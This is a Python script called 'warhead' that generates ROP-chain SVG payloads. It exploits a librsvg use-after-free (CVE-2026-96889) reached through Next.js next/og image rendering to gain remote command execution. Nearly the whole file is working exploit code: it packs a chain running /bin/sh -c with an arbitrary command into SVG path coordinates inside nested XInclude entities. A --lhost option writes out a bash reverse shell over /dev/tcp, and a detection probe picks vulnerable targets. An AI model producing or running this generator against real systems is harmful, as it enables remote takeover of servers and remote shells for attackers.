#!/usr/bin/env python3
"""warhead — self-contained ROP payload generator for the nextstrike-og chain.

Builds the librsvg use-after-free payload (CVE-2026-96889 delivery via
next/og image smuggling) for an arbitrary command (<= 71 bytes, printable
ASCII), given a gadget table for the target's node build. Tables are produced
with harness/find-gadgets.py from lion9453/CVE-2026-96889-nextjs-rce; one
for node v24.22.3 ships beside this file as g-v24.22.3.json.

Standard library only. Authorized testing only.
"""

import argparse
import base64
import json
import struct
import sys

NS = "http://www.w3.org/2001/XInclude"
MARK = "<!--ftypavif-->"
MAX_COMMAND_BYTES = 71
TARGET_PATH_LENGTH = 1270


def bytes_to_double(s):
    b = s.encode("ascii", "replace")[:8].ljust(8, b"\0")
    return struct.unpack("<d", b)[0]


def addr_to_double(n):
    return struct.unpack("<d", struct.pack("<Q", n))[0]


def coord(d):
    if d == 0:
        return "0"
    t = repr(d)
    if "e" in t:
        m, e = t.split("e")
        t = m + "e" + ("+" if int(e) >= 0 else "") + str(int(e))
    return t


def build_rop(command, g):
    if len(command) > MAX_COMMAND_BYTES:
        raise ValueError(f"command is {len(command)} bytes; max is {MAX_COMMAND_BYTES}")
    for ch in command:
        if not (0x20 <= ord(ch) <= 0x7E):
            raise ValueError("command must be printable ASCII")
    terminated = command + "\0"
    cmd_qwords = [bytes_to_double(terminated[o : o + 8]) for o in range(0, len(terminated), 8)]
    scratch = g["SCRATCH"]
    argv = scratch + 16 + len(cmd_qwords) * 8
    writes = [
        bytes_to_double("/bin/sh"),
        bytes_to_double("-c"),
        *cmd_qwords,
        addr_to_double(scratch),
        addr_to_double(scratch + 8),
        addr_to_double(scratch + 16),
        0,
    ]
    chain = [0] * g["SLACK"] + [addr_to_double(g["POP_RDI"]), addr_to_double(scratch)]
    for v in writes:
        chain += [addr_to_double(g["POP_RAX"]), v, addr_to_double(g["STOSQ_RET"])]
    chain += [
        addr_to_double(g["POP_RDI"]), addr_to_double(scratch),
        addr_to_double(g["POP_RSI"]), addr_to_double(argv),
        addr_to_double(g["POP_RDX"]), 0, addr_to_double(g["EXECVE_PLT"]),
    ]
    if len(chain) > 60:
        raise ValueError("ROP chain does not fit the proved layout")
    return chain


def build_path(rop, g):
    pivot_stack = addr_to_double(g["PIVOT_STACK"])
    pivot_load = addr_to_double(g["PIVOT_LOAD"])
    cmds = {
        "M": "M0 0", "C": "C0 0 0 0 0 0", "A": "A1 1 0 0 0 0 0",
        "P": "A1 1 0 0 1 0 0",
        "R": f"A0 {coord(pivot_stack)} {coord(pivot_load)} 0 0 0 0",
        "H": "H0", "Z": "Z",
    }
    kinds = ["M"] * 152
    for i in range(24, 30):
        kinds[i] = "Z"
    kinds[30] = "A"
    for i in range(41, 54):
        kinds[i] = "Z"
    kinds[54] = "H"
    kinds[60] = "A"
    kinds[61] = kinds[62] = kinds[63] = "H"
    kinds[132] = "P"
    kinds[136] = "Z"
    kinds[137] = "R"
    for i in range(144, 152):
        kinds[i] = "C"
    path_commands = [cmds[k] for k in kinds]
    coords = [coord(d) for d in rop]
    coords += ["0"] * max(0, 60 - len(coords))
    for i in range(138, 144):
        off = (i - 138) * 2
        path_commands[i] = f"M{coords[off]} {coords[off + 1]}"
    for i in range(144, 152):
        off = 12 + (i - 144) * 6
        path_commands[i] = "C" + " ".join(coords[off : off + 6])
    return f'<path stroke="black" d="{" ".join(path_commands)}"/>'


def rce_payload(command, pad_baseline, g):
    path = build_path(build_rop(command, g), g)
    pad = pad_baseline + TARGET_PATH_LENGTH - len(path)
    if pad < 0:
        raise ValueError("path exceeds proved entity layout")
    included = (
        '<?xml version="1.0"?>\n'
        '<!DOCTYPE svg [<!ENTITY active "R">]>\n'
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"/>'
    )
    include = (
        f'<xi:include xmlns:xi="{NS}" href="data:image/svg+xml;base64,'
        + base64.b64encode(included.encode()).decode() + '" parse="xml"/>'
    )
    expansion = " " * pad + include + path
    nested = (
        '<?xml version="1.0"?>\n'
        f"<!DOCTYPE svg [<!ENTITY active '{expansion}'>]>\n"
        f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="{NS}" width="64" height="64">'
        "&active;</svg>"
    )
    nested_url = "data:image/svg+xml," + _encode_component(nested)
    return (
        MARK + f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="{NS}" width="64" height="64">'
        + f'<xi:include xmlns:xi="{NS}" href="{nested_url}" parse="xml"/>' + "</svg>"
    )


def _encode_component(s):
    # JS encodeURIComponent semantics, with %20 turned back into literal spaces
    from urllib.parse import quote

    return quote(s, safe="-_.!~*'()").replace("%20", " ")



def detection_probe(pairs=5):
    """Non-destructive N-pair duplicate-entity probe (no ROP, no command).

    On vulnerable librsvg (< the RUSTSEC-2026-0305 fix) the render fails
    (typically "PCDATA invalid Char value 0"); on patched builds it renders
    clean. This is the finger fire.py uses before committing to a kill.
    """
    included = '<!DOCTYPE svg [<!ENTITY {name} "R">]><svg xmlns="http://www.w3.org/2000/svg"/>'
    include = lambda name: (
        f'<xi:include xmlns:xi="{NS}" href="data:image/svg+xml;base64,'
        + base64.b64encode(included.format(name=name).encode()).decode() + '" parse="xml"/>'
    )
    decls = "\n".join(
        f'  <!ENTITY e{i} \'{include("e" + str(i))}\'>' for i in range(pairs)
    )
    refs = "".join(f"&e{i};" for i in range(pairs))
    return (
        '<?xml version="1.0"?>\n'
        f"<!DOCTYPE svg [\n{decls}\n]>\n"
        f'<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="{NS}" width="64" height="64">'
        f"{refs}</svg>\n"
    )

def load_table(path):
    table = json.load(open(path))
    g = table["resolved"] if "resolved" in table else table
    for slot in ("POP_RDI", "POP_RAX", "POP_RSI", "POP_RDX", "STOSQ_RET",
                 "PIVOT_LOAD", "PIVOT_STACK", "SCRATCH", "EXECVE_PLT", "SLACK"):
        if slot not in g:
            raise ValueError(f"gadget table {path} lacks {slot}")
    return {k: (int(v, 16) if isinstance(v, str) else int(v)) for k, v in g.items()}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--command", help="shell command to execute on the target")
    parser.add_argument("--lhost", help="reverse shell target host:port (builds the command)")
    parser.add_argument("--table", required=True, help="gadget table json for the target node build")
    parser.add_argument("--pad", type=int, default=23171, help="payload pad (heap-layout knob)")
    parser.add_argument("-o", "--output", required=True, help="payload svg to write")
    args = parser.parse_args()

    command = args.command
    if args.lhost:
        command = f"bash -c 'bash -i>&/dev/tcp/{args.lhost} 0>&1'"
    if not command:
        parser.error("one of --command or --lhost is required")

    g = load_table(args.table)
    payload = rce_payload(command, args.pad, g)
    with open(args.output, "w") as fh:
        fh.write(payload)
    print(f"wrote {args.output} ({len(payload)} bytes, command: {command!r}, pad {args.pad})")


if __name__ == "__main__":
    sys.exit(main())
